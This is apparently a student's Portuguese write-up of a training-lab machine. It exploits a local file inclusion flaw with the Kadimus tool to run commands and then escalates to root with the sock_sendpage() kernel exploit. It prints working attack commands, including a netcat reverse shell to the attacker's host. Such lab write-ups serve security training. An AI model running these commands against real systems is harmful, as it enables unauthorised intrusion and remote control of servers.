# Maq113 - Cavucar aos 80km — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** WEB - Local and Remote File Include
- **Alvo:** `192.168.10.113`
- **Data:** 10/02/2026 *(última edição no Notion)*

---

## 1. Descoberta e Exploração (LFI → RCE com Kadimus)

Com a dica da aula de que havia um endpoint `/lfi`, utilizei a ferramenta **Kadimus** para explorar a vulnerabilidade de **Local File Inclusion (LFI)** e executar comandos remotamente:

```bash
/opt/kadimus/kadimus -u "http://192.168.10.113/lfi/menu.php?pagina=link1.php" -T data --parameter pagina -c 'whoami' --retry 0
```

Confirmada a execução de comandos, verifiquei a localização e versão do `netcat`:

```bash
/opt/kadimus/kadimus -u "http://192.168.10.113/lfi/menu.php?pagina=link1.php" -T data --parameter pagina -c 'whereis nc' --retry 0
# nc: /bin/nc.traditional /usr/share/man/man1/nc.1.gz
```

Como o binário era o `nc.traditional` (com suporte à flag `-e`), abri um *listener* na minha máquina e disparei a *reverse shell*:

```bash
/opt/kadimus/kadimus -u "http://192.168.10.113/lfi/menu.php?pagina=link1.php" -T data --parameter pagina -c '/bin/nc.traditional 192.168.100.2 4455 -e /bin/bash' --retry 0
```

## 2. Escalação de Privilégios (`sock_sendpage()`)

Com a shell aberta, verifiquei o sistema com `uname -a` e `cat /etc/issue`. A versão do kernel Ubuntu era vulnerável ao exploit local **`sock_sendpage()`**, que utilizei para elevar privilégios até `root`.

## 3. Captura da Flag

- **Flag:** `<FLAG_REDACTED>`
